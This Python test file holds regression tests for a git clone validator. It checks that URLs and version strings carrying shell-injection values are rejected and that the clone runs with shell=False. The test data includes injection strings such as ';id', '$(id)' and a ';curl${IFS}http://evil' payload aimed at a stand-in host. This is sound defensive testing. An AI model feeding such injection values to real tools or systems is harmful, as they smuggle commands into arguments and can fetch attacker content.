"""V-01d: regression tests for safe git clone validation.

Reject shell-injection URLs/versions; accept clean targets without actually cloning.
"""

from __future__ import annotations

import unittest
from unittest.mock import patch

from compass_metrics.safe_git import clone_repo, safe_clone_target


class SafeGitRejectionTests(unittest.TestCase):
    def test_reject_semicolon_in_repo_url(self):
        url = 'https://gitee.com/openharmony/docs;id'
        self.assertIsNone(safe_clone_target(url, 'v1'))
        self.assertEqual(clone_repo(url, 'v1', '/tmp/safe_git_test', lambda: 't', lambda: 't'), (False, None))

    def test_reject_semicolon_in_version(self):
        url = 'https://gitee.com/openharmony/docs'
        self.assertIsNone(safe_clone_target(url, 'v1;id'))
        self.assertEqual(
            clone_repo(url, 'v1;id', '/tmp/safe_git_test', lambda: 't', lambda: 't'),
            (False, None),
        )

    def test_accept_clean_github_target_without_cloning(self):
        url = 'https://github.com/octocat/Hello-World'
        version = 'master'
        self.assertEqual(
            safe_clone_target(url, version),
            ('github.com', 'octocat/Hello-World', 'Hello-World', 'master'),
        )

    def test_reject_command_substitution_and_ifs_payloads(self):
        payloads = [
            ('https://gitee.com/a/b$(id)', 'v1'),
            ('https://gitee.com/x/y;curl${IFS}http://evil', 'v1'),
            ('https://gitee.com/openharmony/docs', '$(id)'),
            ('https://evil.com/a/b', 'v1'),
        ]
        for url, version in payloads:
            with self.subTest(url=url, version=version):
                self.assertIsNone(safe_clone_target(url, version))
                self.assertEqual(
                    clone_repo(url, version, '/tmp/safe_git_test', lambda: 't', lambda: 't'),
                    (False, None),
                )

    def test_accept_atomgit_and_gitcode_hosts(self):
        self.assertIsNotNone(safe_clone_target('https://atomgit.com/owner/repo', 'v1'))
        self.assertIsNotNone(safe_clone_target('https://gitcode.com/owner/repo', 'v1.2.3'))

    @patch('compass_metrics.safe_git.subprocess.run')
    def test_clone_repo_uses_shell_false(self, mock_run):
        mock_run.return_value.returncode = 1
        clone_repo(
            'https://github.com/octocat/Hello-World',
            'master',
            '/tmp/safe_git_test',
            lambda: 'token',
            lambda: 'token',
        )
        self.assertTrue(mock_run.called)
        kwargs = mock_run.call_args.kwargs
        self.assertIs(kwargs.get('shell'), False)
        args = mock_run.call_args.args[0]
        self.assertEqual(args[:3], ['git', 'clone', '--branch'])


if __name__ == '__main__':
    unittest.main()
